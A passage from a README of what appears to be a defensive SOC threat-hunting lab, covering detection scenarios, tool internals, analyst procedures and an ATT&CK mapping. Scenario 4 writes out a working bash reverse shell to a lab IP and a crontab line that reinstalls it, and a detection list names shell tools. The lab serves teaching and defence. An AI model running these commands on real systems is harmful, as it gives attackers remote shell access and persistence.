   tail -n 20 /opt/zeek/logs/current/dns.log | zeek-cut query qtype_name answers | head -5
   ```
   *Output:*
   ```text
   cm9vdDp4OjA6MDpyb290Oi9yb290.exfil.c2domain.local   A   -
   Oi9iaW4vYmFzaApkYWVtb246eDox.exfil.c2domain.local   A   -
   OjE6ZGFlbW9uOi91c3Ivc2Jpbjov.exfil.c2domain.local   A   -
   ```
2. **RITA Exploded DNS Analysis:**
   ```bash
   rita show-exploded-dns soc-hunt --limit 5
   ```
   *Output flags domains with thousands of high-entropy subdomains resolving to the same authoritative namespace.*
3. **Sigma Rule Detection:** Sigma rule `08-integrations/sigma-rules/dns-tunneling.yml` matches queries where the subdomain character count exceeds 40 characters.

---

### Scenario 4 — Reverse Shell Execution & Persistence Hunting (T1059.004, T1053.003, T1543)

#### Adversary Simulation (Kali Linux — `192.168.20.10`)
The attacker establishes an interactive bash reverse shell and establishes persistence via cron:

```bash
# On Kali (Listener)
nc -lvnp 4444

# On Target (Payload Execution)
bash -i >& /dev/tcp/192.168.20.10/4444 0>&1 &

# Persistence via Crontab (within the shell)
(crontab -l 2>/dev/null; echo "*/5 * * * * bash -i >& /dev/tcp/192.168.20.10/4444 0>&1") | crontab -
```

#### Sensor Telemetry & Detection Mechanics
1. **OSQuery Differential Log:** Within 60 seconds, OSQuery's `soc-detections.conf` pack flags the outbound connection from an interactive shell interpreter:
   ```bash
   # On Target VM (192.168.30.10)
   sudo grep -E "reverse_shell_established|cron_persistence" /var/log/osquery/osqueryd.results.log | jq .
   ```
   *Output:*
   ```json
   {
     "name": "reverse_shell_established",
     "action": "added",
     "columns": {
       "pid": "4819",
       "name": "bash",
       "cmdline": "bash -i",
       "remote_address": "192.168.20.10",
       "remote_port": "4444"
     }
   }
   ```
2. **Velociraptor Live Hunting:**
   - The analyst opens Velociraptor UI (`https://192.168.50.30:8889`) and triggers the custom hunting artifact `SOCLab.HuntPersistence.yaml`.
   - VQL query executes across all endpoints in 2 seconds:
     ```sql
     SELECT FullPath, Mtime, read_file(filename=FullPath, length=500) AS Content
     FROM glob(globs=["/var/spool/cron/crontabs/*", "/etc/cron*/*"])
     WHERE Content =~ "bash|sh|nc|curl"
     ```
   - Results display the rogue crontab entry, owner UID, and file creation timestamp.

---

### Scenario 5 — Threat Intelligence Correlation & Active Ingestion (T1190, T1566)

#### Threat Feed Synchronization
1. **Feed Aggregation:** In MISP (`https://192.168.60.10`), feeds such as abuse.ch URLhaus and ThreatFox download active C2 infrastructure indicators.
2. **Automated Extraction:** The synchronization script runs:
   ```bash
   # On MISP VM
   python3 /opt/soc-threat-hunting-lab/05-misp/scripts/ioc-sync.py --mode sync
   ```
   *Action:* Ingests 5,000+ active malicious IP indicators and updates `/var/ossec/etc/lists/misp-malicious-ips` and `/etc/osquery/packs/misp-iocs.conf`.

#### Adversary Simulation & Ingestion Validation
The victim system makes a request to a staged MISP-flagged IP:
```bash
# On Target VM
curl -s http://185.220.101.47/test_download > /dev/null || true
```
- **Detection:** The connection is caught by the OSQuery socket watcher and Zeek's `conn.log`.
- **Enrichment:** `ioc-sync.py` matches the target IP `185.220.101.47` against MISP's database, tagging the resulting alert in TheHive with `MISP:ThreatFox`, `Malware:CobaltStrike`, and `Confidence:High`.

---

### Scenario 6 — Automated Incident Response & Host Containment (T1041, T1021)

#### Closed-Loop SOAR Workflow
When TheHive receives an alert with tags `Severity:Critical` and `Detection:ReverseShell`:

1. **TheHive Webhook:** Emits an HTTP POST payload to Shuffle SOAR (`http://192.168.60.30:3001/api/v1/hooks/...`).
2. **Shuffle Playbook Execution:**
   - **Step 1:** Verifies the destination IP reputation against the MISP API.
   - **Step 2:** Calls the Velociraptor API (`POST /api/v1/run-vql`) to execute host network isolation on `192.168.30.10`:
     ```sql
     LET _ = linux_firewall_isolate(action="isolate")
     SELECT * FROM info()
     ```
   - **Step 3:** Injects an iptables drop rule on the network perimeter for the attacker IP `192.168.20.10`.
   - **Step 4:** Appends a containment audit log to TheHive Case #102:
     ```text
     [SOAR Containment] Host 192.168.30.10 isolated successfully via Velociraptor.
     Attacker IP 192.168.20.10 added to firewall blocklist.
     Analyst assigned: analyst1@soc-lab.local
     ```

---

## 🔬 Technical Deep-Dive: Detection Mechanics & Core Security Theory

### 1. Network Security Monitoring & Zeek Protocol Analysis Engine

Traditional signature-based Network Intrusion Detection Systems (NIDS) like Snort or Suricata evaluate packets against static regular expressions. In contrast, **Zeek (formerly Bro)** operates as an event-driven protocol interpreter that turns raw packet streams into structured semantic state.

```
       Raw Packets (eth1 TAP / SPAN)
                    │
                    ▼
     ┌─────────────────────────────┐
     │   Event Engine Core (C++)   │
     │  - IP Defragmentation       │
     │  - TCP Stream Reassembly    │
     │  - Dynamic Protocol Detect  │
     └──────────────┬──────────────┘
                    │ Protocol Events (e.g. http_request, dns_request)
                    ▼
     ┌─────────────────────────────┐
     │   Zeek Policy Script Engine │
     │  - State Machine Tracking   │
     │  - JA3/JA3S Fingerprinting  │
     │  - Notice Generation Rules  │
     └──────────────┬──────────────┘
                    │
        Structured JSON Log Streams
   (conn.log, dns.log, ssl.log, http.log, notice.log)
```

- **Dynamic Protocol Detection (DPD):** Zeek does not rely solely on standard destination ports (e.g., port 80 for HTTP). If an adversary establishes a Metasploit HTTP payload over port 4444 or 8443, Zeek identifies the protocol handshake dynamically and triggers the HTTP analyzer.
- **JA3/JA3S Fingerprinting:** When an endpoint initiates an encrypted TLS connection, the client sends a `ClientHello` packet containing supported cipher suites, TLS extensions, and elliptic curve formats. These parameters are combined into an ordered string and MD5 hashed into a **JA3 fingerprint**:
  $$\text{JA3} = \text{MD5}(\text{SSLVersion,Ciphers,Extensions,EllipticCurves,EllipticCurvePointFormats})$$
  Because malware developers frequently use specific cryptographic libraries (such as custom Go binaries, WinINet, or Cobalt Strike defaults), the JA3 fingerprint identifies the malicious tool regardless of domain rotation, IP infrastructure changes, or full end-to-end payload encryption.

---

### 2. RITA Mathematical Modeling for C2 Beaconing Detection

Adversaries deploying Command and Control (C2) frameworks (e.g., Cobalt Strike, Sliver, Mythic) configure implants to call back to external listener nodes at predetermined intervals. Real Intelligence Threat Analytics (**RITA**) imports Zeek `conn.log` streams and computes statistical metrics across every client-server IP pair over time:

1. **Interval Delta Regularity:** Let $t_1, t_2, \dots, t_n$ be connection timestamps between host $A$ and host $B$. The connection delta is defined as $\Delta t_i = t_{i+1} - t_i$. RITA evaluates the probability density function of $\Delta t$. In human-driven browsing, intervals follow a Poisson-like or highly random distribution with high variance. In automated beacons, interval deltas concentrate tightly around the configured sleep duration.
2. **Skewness & Kurtosis Scoring:**
   - **Skewness:** Measures the asymmetry of delta intervals around the mean. Beacons with consistent intervals exhibit near-zero skewness.
   - **Kurtosis:** Measures the "tailedness" of the distribution. Beacons exhibit high positive kurtosis (leptokurtic peaks) around the interval frequency.
3. **Data Uniformity (Byte Sizing):** Automated heartbeats carry identical or nearly identical request and response payloads ($|b_{\text{orig}}|$ and $|b_{\text{resp}}|$). RITA scores byte-count variance alongside timestamp variance:
   $$\text{BeaconScore} = w_1 \cdot S_{\text{time}} + w_2 \cdot S_{\text{freq}} + w_3 \cdot S_{\text{bytes}} + w_4 \cdot S_{\text{bimodal}}$$
   A composite score approaching $1.0$ indicates deterministic machine execution, allowing SOC analysts to hunt stealthy implants even when adversaries configure jitter (e.g., sleep $60\text{s} \pm 20\%$).

---

### 3. Arkime Full Packet Capture & Session Reconstruction Mechanics

While Zeek generates lightweight transaction metadata, Arkime preserves raw packet frames to provide ground truth for deep forensic analysis:

- **Ring-Buffer Ingestion:** Arkime uses `AF_PACKET` with memory-mapped buffers (`PACKET_MMAP`) to capture gigabits of network traffic without kernel drop overhead.
- **Session Profile Indexing:** Rather than indexing individual packets into Elasticsearch (which would cause index explosion), Arkime groups packets into bi-directional **TCP/UDP sessions**. Metadata, SPI (Session Profile Information), protocol decoders, and byte histograms are indexed, while the raw payloads are written sequentially to append-only `.pcap` files on disk.
- **Payload De-obfuscation:** Analysts can reconstruct full application-layer conversations in ASCII or hexadecimal. For example, if an attacker uploads a webshell via an HTTP `POST` request, Arkime reconstructs the multi-part form data, allowing immediate extraction of the uploaded file hash without requiring endpoint file recovery.

---

### 4. Velociraptor VQL Architecture & Live Digital Forensics

Velociraptor departs from traditional endpoint agents by functioning as an extensible, query-driven forensic operating system based on **VQL (Velociraptor Query Language)**:

```
  SOC Analyst (Web UI / API)
              │
              │ Dispatches VQL Artifact
              ▼
   Velociraptor Central Server
              │
              │ Cryptographic gRPC Polling Stream
              ▼
    Velociraptor Endpoint Client
    ┌───────────────────────────┐
    │  VQL Execution Engine     │
    │  - Memory Process Dump    │
    │  - YARA Scanning Plugin   │
    │  - NTFS / Ext4 Parser     │
    │  - Network Socket Filter  │
    └───────────────────────────┘
```

- **Declarative Endpoint State:** Instead of pre-baking rigid detection logic into the agent binary, queries are defined declaratively in YAML artifacts:
  ```sql
  SELECT Pid, Name, CommandLine, Exe,
         hash(path=Exe) AS Hashes
  FROM pslist()
  WHERE CommandLine =~ "cmd.exe|powershell.exe|bash"
  ```
- **Live Memory Forensics:** Velociraptor can scan process memory using YARA signatures, dump memory pages to disk, inspect loaded dynamic libraries (`/proc/$PID/maps` or Windows PEB), and carve unallocated space without taking the endpoint offline.

---

### 5. OSQuery Schema Architecture & File Integrity Monitoring (FIM)

OSQuery exposes an operating system as a relational database using a modular SQLite virtualization engine:

- **Virtual Tables:** Querying `SELECT * FROM processes` does not query an on-disk SQLite table; rather, SQLite's virtual table interface queries the underlying operating system APIs (`/proc` on Linux, Task Manager APIs on Windows) in memory on-demand.
- **Differential Result Logging:** OSQuery's background daemon `osqueryd` executes scheduled queries and compares results against its local **RocksDB** key-value storage. It produces JSON log records tagged with:
  - `"action": "added"`: A new state entity has appeared (e.g., a new listening port, newly created SUID binary, or new user).
  - `"action": "removed"`: An entity has terminated or been deleted.
- **File Integrity Monitoring (FIM):** By leveraging Linux `inotify` or Windows ReadDirectoryChangesW subsystems, OSQuery detects write, move, and permission changes across sensitive directories (`/etc/`, `/bin/`, `/usr/bin/`, `/var/spool/cron/`) in sub-second timeframes.

---

### 6. MISP Threat Intelligence Lifecycle & Automated Distribution

Threat intelligence is only actionable when operationalized at machine speed. In this lab:

```
    External OSINT Feeds (URLhaus, Feodo, CIRCL)
                       │
                       ▼
    MISP Platform (Indicator Correlation Engine)
                       │
                       │ 30-Minute Ingestion Daemon (ioc-sync.py)
                       ▼
       ┌───────────────┴───────────────┐
       │                               │
       ▼                               ▼
  OSQuery Pack                   TheHive 5 Feed
(/etc/osquery/packs/misp-iocs)   (Observable Cross-Match)
```

- **Taxonomies & Galaxies:** Every indicator ingested is tagged with standardized classification frameworks including Admiralty scale reliability, MITRE ATT&CK Enterprise TTPs, and Threat Actor attributions.
- **Zero-Latency Ingestion:** The background daemon `ioc-sync.py` pulls active indicators and transforms them into local OSQuery query configurations:
  ```sql
  SELECT p.name, p.pid, n.remote_address
  FROM process_open_sockets n JOIN processes p ON n.pid = p.pid
  WHERE n.remote_address IN (SELECT value FROM misp_malicious_ips);
  ```
  If any endpoint initiates a connection to an active C2 node cataloged in MISP, an alert fires instantly across both endpoint and network visibility planes.

---

### 7. TheHive 5 & Cortex Orchestrated Investigation Framework

TheHive acts as the central workbench and incident repository for the SOC:

- **Data Model:** Built upon JanusGraph and Apache Cassandra, TheHive stores security alerts, cases, observables, and forensic artifacts in a distributed graph database. This preserves relationships between diverse entities (e.g., matching a domain across three unrelated cases investigated by different analysts).
- **Observable Enrichment Pipeline:** When an alert is promoted to a case, observables (IP addresses, domain names, file hashes, email headers) are submitted to **Cortex** via REST API. Cortex executes independent modular Docker containers (Analyzers) that query external reputation sources (VirusTotal, AbuseIPDB, Shodan) and append cryptographic verdicts directly to the case observable table.

---

### 8. Shuffle SOAR Playbook Design & Automated Incident Remediation

Shuffle provides the decision-and-action layer that connects analytical detection to defensive containment:

- **Event-Driven Webhook Architecture:** TheHive emits JSON events upon state triggers (e.g., case creation, tag addition).
- **Execution Workers:** Shuffle workers parse JSON trees, evaluate conditional logic gates (e.g., `if observable.reputation == "malicious" && case.severity >= 3`), and dispatch containment actions over authenticated APIs.
- **Automated Host Quarantine:** Rather than requiring manual firewall configuration by a junior analyst at 3 AM, Shuffle executes an authenticated VQL call to the Velociraptor server:
  ```sql
  LET _ = linux_firewall_isolate(action="isolate")
  ```
  The endpoint drops all inbound and outbound network connectivity except for the secure Velociraptor management channel, neutralizing lateral movement and data exfiltration in seconds.

---

## 📋 SOC Analyst Tiered Standard Operating Procedures (SOPs)

### Tier 1: Alert Triage & Initial Validation SOP

```
[Incoming Alert in TheHive Queue]
         │
         ▼
 1. Check Alert Source & Signature
    - Zeek Notice / RITA Beacon / OSQuery Socket
         │
         ▼
 2. Verify Observables against Cortex / MISP
    - Is the IP/Domain flagged in threat feeds?
    - Are multiple hosts communicating with the target?
         │
         ├─────────────────────────────────────────┐
         │ False Positive                          │ Confirmed True Positive
         ▼                                         ▼
 3. Dismiss Alert                          4. Escalate to Incident Case
    - Document rationale in notes             - Apply Incident Response Template
    - Tag as FP:BenignNoise                   - Assign severity (Medium / High / Critical)
    - Close alert in queue                    - Hand off to Tier 2 Analyst
```

### Tier 2: Deep Forensic Investigation & Scope Assessment SOP

1. **PCAP Pivot in Arkime:**
   - Filter by source IP, destination IP, and attack timestamp in Arkime (`http://192.168.50.20:8005`).
   - Extract raw application stream; inspect HTTP request methods, POST body payloads, and TLS SNI strings.
   - If executable binaries or script files were downloaded over the wire, export the session PCAP and calculate SHA256 hashes.
2. **Endpoint Triage via Velociraptor:**
   - Open Velociraptor console (`https://192.168.50.30:8889`) and target the compromised host.
   - Run process list artifact (`Generic.Client.Info`) and inspect process tree lineage (PPID to PID).
   - Execute persistence hunt (`SOCLab.HuntPersistence.yaml`) to inspect crontabs, systemd service units, and authorized SSH keys.
3. **Containment Execution:**
   - If an active C2 session or reverse shell is observed, trigger network isolation through Shuffle or directly in Velociraptor.

### Tier 3: Proactive Threat Hunting & Detection Engineering SOP

1. **Hypothesis Formulation:** Develop threat hunting hypotheses based on emerging intelligence reports (e.g., novel living-off-the-land techniques or evasive DNS tunneling).
2. **Fleet-Wide Hunting:**
   - Formulate custom VQL hunts in Velociraptor across all registered endpoints.
   - Run historical aggregation queries in Zeek logs using `zeek-cut` and RITA statistical tools.
3. **Detection Rule Deployment (Detection-as-Code):**
   - Author a new Sigma rule capturing the identified adversary tradecraft.
   - Deploy matching detection logic into OSQuery query packs (`04-osquery/packs/soc-detections.conf`) and custom Zeek scripts (`/opt/zeek/share/zeek/site/soc-detection.zeek`).
   - Submit identified indicator IOCs into MISP to safeguard the entire infrastructure.

---

## 🛡️ Detection Engineering: Sigma Rules & VQL Artifacts

The repository includes detection-as-code assets for both network and endpoint layers:

### 1. Portable Sigma Rules (`08-integrations/sigma-rules/`)
- `c2-beaconing.yml`: Detects high-frequency outbound connection patterns matching C2 callback profiles.
- `reverse-shell.yml`: Detects interactive shell binaries (`bash`, `sh`, `nc`, `python`) bound to non-standard outbound TCP ports.
- `dns-tunneling.yml`: Detects high-entropy, long subdomain queries characteristic of data exfiltration or tunneling protocols.
- `cron-persistence.yml`: Detects newly created or modified crontab tasks referencing remote network protocols or obfuscated interpreters.

### 2. Custom Velociraptor Hunting Artifacts (`03-velociraptor/artifacts/`)
- `SOCLab.HuntPersistence.yaml`: Inspects crontabs, user startup services, `~/.ssh/authorized_keys`, and systemd unit files across thousands of hosts simultaneously.

### 3. OSQuery Threat Packs (`04-osquery/packs/`)
- `soc-detections.conf`: 12 continuous scheduled queries inspecting process open sockets, listening ports, SUID binaries, and shell histories.
- `incident-response.conf`: 15 ad-hoc live forensic queries for memory mappings, loaded kernel modules, and open file handles.

---

## 📊 MITRE ATT&CK Matrix Mapping

The lab provides comprehensive detection and hunting coverage mapped against 35 distinct MITRE ATT&CK Enterprise techniques:

```
┌─────────────────────────────────────────────────────────────────────────────────────────────────┐
│                                 MITRE ATT&CK COVERAGE MATRIX                                     │
├─────────────────┬─────────────────┬───────────────────┬───────────────────┬─────────────────────┤
│ Reconnaissance  │ Initial Access  │ Execution         │ Persistence       │ Privilege Escalation│
├─────────────────┼─────────────────┼───────────────────┼───────────────────┼─────────────────────┤
│ T1046 (Scan)    │ T1190 (Exploit) │ T1059 (Cmd Shell) │ T1053.003 (Cron)  │ T1548 (Abuse Elev.) │
│ T1595 (Active)  │ T1566 (Phishing)│ T1059.004 (Unix)  │ T1543 (Services)  │ T1548.001 (SUID)    │
│                 │                 │ T1203 (Client Exp)│ T1098.004 (SSH Key│ T1068 (Vulnerability│
│                 │                 │                   │ T1505.003 (Websh.)│                     │
├─────────────────┼─────────────────┼───────────────────┼───────────────────┼─────────────────────┤
│ Defense Evasion │ Cred Access     │ Discovery         │ Lateral Movement  │ Command & Control   │
├─────────────────┼─────────────────┼───────────────────┼───────────────────┼─────────────────────┤
│ T1055 (Process) │ T1003 (Dump)    │ T1049 (Net Conn)  │ T1021 (Remote Svc)│ T1071 (App Layer C2)│
│ T1574 (Preload) │ T1110 (Brute)   │ T1082 (Sys Info)  │ T1021.002 (SMB)   │ T1071.004 (DNS C2)  │
│ T1564 (Hidden)  │                 │ T1057 (Process)   │ T1021.004 (SSH)   │ T1572 (Tunneling)   │
│ T1036 (Masq.)   │                 │                   │                   │ T1571 (Non-Std Port)│
└─────────────────┴─────────────────┴───────────────────┴───────────────────┴─────────────────────┘
```

*For complete technique-by-technique mapping and detection source breakdowns, see [`docs/detection-coverage.md`](docs/detection-coverage.md).*

---

## 🔌 Service Port Reference & Operational Commands

| Service Name | Host IP | Port | Protocol | Default Credentials / Authentication |
|---|---|---|---|---|
| **Zeek Sensor** | `192.168.50.10` | 22 | SSH | User configured SSH key |
| **RITA API / Web** | `192.168.50.10` | 4380 | HTTPS | Local certificate |
| **Arkime Web UI** | `192.168.50.20` | 8005 | HTTP | `admin` / Password set during install |
| **Elasticsearch** | `192.168.50.20` | 9200 | HTTP | Internal access only |
| **Velociraptor GUI** | `192.168.50.30` | 8889 | HTTPS | `admin` / Password set during install |
| **Velociraptor Agent**| `192.168.50.30` | 8000 | gRPC / TLS | Client certificate config |
| **MISP Web Console** | `192.168.60.10` | 443 | HTTPS | `admin@soc-lab.local` / Set during install |
| **TheHive 5** | `192.168.60.20` | 9000 | HTTP | `admin@thehive.local` / `secret` |
| **Cortex** | `192.168.60.20` | 9001 | HTTP | `admin` / Password set during install |
| **Shuffle SOAR** | `192.168.60.30` | 3001 | HTTP/HTTPS | User created on first login |

### Quick Operational Command Reference

```bash
# Zeek: Check running status and capture statistics
/opt/zeek/bin/zeekctl status

# RITA: Run manual analysis on the current Zeek connection logs
cd /opt/zeek/logs/current && rita import . soc-hunt && rita show-beacons soc-hunt

# Arkime: Check packet capture indexing process
sudo systemctl status arkimecapture

# OSQuery: Execute an interactive SQL query on the endpoint
sudo osqueryi "SELECT pid, name, path, cmdline FROM processes WHERE name LIKE '%nc%';"

# Velociraptor: Run a standalone VQL query from the terminal
velociraptor --config /etc/velociraptor/server.config.yaml query "SELECT * FROM info()"

# Integration Services: Check forwarder daemon logs
sudo journalctl -u soc-rita-forwarder -f
sudo journalctl -u soc-zeek-forwarder -f
sudo journalctl -u soc-misp-sync -f
```

---

# 👤 Author

## Sandeep Mothukuri

**Senior SOC Analyst (L3) · Detection Engineering · Threat Hunting · Incident Response · Security Engineering**

Focus areas:
- Security Operations (SOC L1 / L2 / L3)
- Threat Hunting & Forensic Analysis
- Detection Engineering & Rule Development (Sigma, YARA, VQL)
- Security Orchestration, Automation & Response (SOAR)
- Threat Intelligence Ingestion & Sharing (MISP)
- Full Packet Capture & Network Security Monitoring
- MITRE ATT&CK Framework Mapping & Gap Analysis

Connect:
- **GitHub:** [@sandeepmothukuri](https://github.com/sandeepmothukuri)
- **Website:** [cybertechnology.in](https://cybertechnology.in)
- **LinkedIn:** [linkedin.com/in/sandeepmothukuri](https://www.linkedin.com/in/sandeepmothukuri)
- **Email:** [sandeep.mothukuris@gmail.com](mailto:sandeep.mothukuris@gmail.com)

---

# 🗂️ All Repositories

| Repository | Focus & Description |
|---|---|
| [AI-SOC-Decision-Engine](https://github.com/sandeepmothukuri/AI-SOC-Decision-Engine) | AI-assisted SOC decision and control plane for automated alert triage, enrichment, and analyst approval workflows. |
| [AI-Augmented-SOC-Lab](https://github.com/sandeepmothukuri/AI-Augmented-SOC-Lab) | AI-augmented security operations combining Wazuh SIEM + TheHive + local Ollama LLMs for assisted triage. |
| [Enterprise-Detection-Engineering-SOC-Lab](https://github.com/sandeepmothukuri/Enterprise-Detection-Engineering-SOC-Lab) | Enterprise 12-tool SOC lab with OpenSearch, Suricata, Zeek, MISP, Caldera, and Velociraptor. |
| [Autonomous-SOC-Lab](https://github.com/sandeepmothukuri/Autonomous-SOC-Lab) | Autonomous SOC architecture with AI-driven threat detection and self-healing response playbooks. |
| [soc-threat-hunting-lab](https://github.com/sandeepmothukuri/soc-threat-hunting-lab) | Threat detection and hunting lab featuring Zeek, RITA, Arkime, Velociraptor, OSQuery, MISP, and Shuffle. |
| [soc-lab-free](https://github.com/sandeepmothukuri/soc-lab-free) | Completely free SOC engineering lab featuring OpenVAS, Wazuh, pfSense, Proxmox Mail Gateway, and Lynis. |
| [SOC-Detection-and-Threat-Hunting-Lab](https://github.com/sandeepmothukuri/SOC-Detection-and-Threat-Hunting-Lab) | Hands-on SOC analyst lab utilizing Wazuh SIEM, Sysmon telemetry, MITRE ATT&CK mapping, and incident response. |
| [PromptSentinel](https://github.com/sandeepmothukuri/PromptSentinel) | Enterprise prompt injection detection engine and AI security firewall for LLM applications. |
| [PromptShield](https://github.com/sandeepmothukuri/PromptShield) | AI Security and SOC detection engineering lab with prompt security telemetry, detection rules, and automated response. |
| [sentinel-detection-engine](https://github.com/sandeepmothukuri/sentinel-detection-engine) | Detection-as-code for Microsoft Sentinel and Defender XDR with KQL queries, SOAR playbooks, and ATT&CK coverage. |

---

### 📄 License

This project is licensed under the MIT License. See [`LICENSE`](LICENSE) for details.
